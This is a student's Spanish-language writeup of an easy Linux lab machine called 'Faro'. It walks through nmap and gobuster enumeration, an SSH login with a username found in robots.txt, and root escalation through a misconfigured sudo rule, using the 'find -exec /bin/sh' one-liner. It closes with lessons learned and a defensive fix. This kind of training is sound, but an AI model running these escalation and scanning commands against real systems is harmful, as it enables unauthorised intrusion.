# [Faro]

| | |
|---|---|
| **Plataforma** | Academia de Ciberseguridad |
| **Dificultad** | Fácil |
| **Sistema** | Linux |
| **Autor del writeup** | Ángel Josué González Delgado |
| **Fecha** | 2026-12-30 |


## Resumen

La máquina virtual contenía una página web con directorios ocultos, los cuales
fueron descubiertos con Gobuster y contaban con una credencial de usuario para
entrar al servidor SSH. Se escaló a root mediante un comando sudo mal
configurado, en este caso `find`.

---

## 1. Reconocimiento

### Escaneo de puertos

```bash
sudo nmap -Pn -n -p- --min-rate 1000 -oN scans/puertos.txt $IP
nmap -Pn -sC -sV -p <puertos> -oN scans/detalle.txt $IP
```

| Puerto | Servicio | Versión |
|---|---|---|
| <puerto> | SSH | <versión> |
| <puerto> | HTTP | <versión> |

![Resultado de Nmap](imagenes/nmap.png)

### Enumeración web

Se utilizó Gobuster.

```bash
gobuster dir -u http://$IP -w <lista> -o scans/web.txt
```

Rutas encontradas:

- `/cgi-bin`
- `/index.html`
- `/robots.txt` → contenía el usuario

![Resultado de Gobuster](imagenes/gobuster.png)

---

## 2. Acceso inicial

El acceso inicial fue mediante Gobuster: ingresé al `robots.txt` y pude obtener
el usuario. Con esa credencial entré por SSH.

```bash
ssh <usuario>@$IP
```

**Usuario obtenido:** `<usuario>`

![Shell inicial](imagenes/ssh.png)

### Flag de usuario

```
user.txt: <flag>
```

---

## 3. Escalada de privilegios

Utilicé `sudo -l` y obtuve como resultado que tenía acceso a `find`.

```bash
sudo -l
```

```
(root) NOPASSWD: /usr/bin/find
```

La técnica utilizada fue `find` (referencia: https://gtfobins.github.io/).

```bash
sudo find . -exec /bin/sh \; -quit
```

Confirmé con `id` y posteriormente utilicé `cat /root/root.txt`, donde estaba la
flag.

```bash
id
# uid=0(root) ...
cat /root/root.txt
```

![id como root](imagenes/root.png)

### Flag de root

```
root.txt: <flag>
```

---

## 4. Lo que aprendí

- **Conceptos nuevos:** aprendí a utilizar de una mejor manera Nmap y conocí más
  a detalle qué extensiones puedo colocar, como `-v` para ver más información.
  Además, `sudo -l`, que permite ver a qué se tiene acceso.
- **Sobre la vulnerabilidad:** se debe tener cuidado con los permisos que se dan
  a los usuarios, como con `find`, ya que este tiene la posibilidad de abrir
  terminales como root.
- **Errores que cometí:** no me di cuenta de que tenía dos VPN abiertas, por lo
  que estuve un tiempo atorado en la parte de Nmap, ya que no localizaba ningún
  puerto abierto. Además, tengo poca experiencia con Nmap y Gobuster; siento que
  se pueden aprovechar mejor sus comandos.
- **Cómo se habría evitado (defensa):** limitando los permisos que se dan a los
  usuarios. En este caso, se debe remover el permiso de sudo sobre `find` para
  mitigar la vulnerabilidad.

---

## Herramientas usadas

nmap, gobuster, ssh, sudo, find
